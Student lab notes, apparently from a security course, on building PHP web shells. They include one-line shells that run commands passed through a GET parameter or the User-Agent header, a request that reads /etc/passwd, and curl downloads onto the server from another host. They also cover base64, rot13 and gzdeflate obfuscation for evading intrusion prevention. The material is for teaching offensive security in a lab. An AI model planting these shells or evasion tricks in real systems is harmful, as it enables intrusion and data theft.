[Next: Browser Exploitation Framework](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-11-1:-Browser-Exploitation-Framework-Lab)

[Back: Insecure Direct Object Reference](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Assignment-9-1:-OWASP-Top-10-Lab-and-Homework-%22Insecure-Direct-Object-Reference%22)

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)

***

[Lab Guide](https://docs.google.com/document/d/1a_cDp2IPhycx0GjYaIkcGR-et3L8_GAiz_IWzvji5Jo/edit)

**Resources**
* Apache_PHP_Base VM
* root/test3
* get IP
* start httpd
* Kali Box

***

**Build a simple PHP Shell allowing command execution through GET request**
* /var/www/html
* create php file using 'system' function for commands passed through GET parameters:
* * 1 line script
* * <?php and ?> to open and close
* * * //<?php system($_GET['cmd']);?>//
* * * //<?php system($_SERVER['HTTP_USER_AGENT'])?>//

"[IP]/file.php?cmd=cat%20/etc/passwd"

***

**PHP Ping Scanner**
* [IP]/file.php?cmd=ping -c1 [IP]

***

**Build a PHP Web Shell with minimal "letters"**

Create a web shell that only has the letters GET in the script:
* collect both:
* * php function (e.g. system)
* * system command (e.g. /etc/passwd)
* * * as **two different GET parameters**
* use & to join multiple GET parameters
* * (http://www.test.com/test.php?firstname=jenny&lastname=cyber )
* * * Underscores (and double underscores, triple underscores...)can be used in (or as) variable names (e.g. $_=foo would be a variable called "_".

***

**User Web Shell to download files to web server**
* curl to download file from another server
* * need to pass "-o /tmp/filename_you_want to  download the file
* * test file that you can use to download: 192.168.4.243/sec335test.txt
* * ls /tmp to list file

***

**Obfuscating passed parameters to evade Intrusion Prevention Systems**

These techniques include:
* base64_encode()   -  Encodes data with MIME base64 encoding
* gzdeflate()   - Compresses a string using DEFLATE data format. 
* gzinflate() decompresses it
* str_rot13()  - Shifts every letter of a given string 13 places in the alphabet

 "/etc/passwd" becomes:
base64: L2V0Yy9wYXNzd2QK
rot13:  /rgp/cnffjq
gzip: ?O-I?/H,..O?


***

[Next: Browser Exploitation Framework](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-11-1:-Browser-Exploitation-Framework-Lab)

[Back: Insecure Direct Object Reference](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Assignment-9-1:-OWASP-Top-10-Lab-and-Homework-%22Insecure-Direct-Object-Reference%22)

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)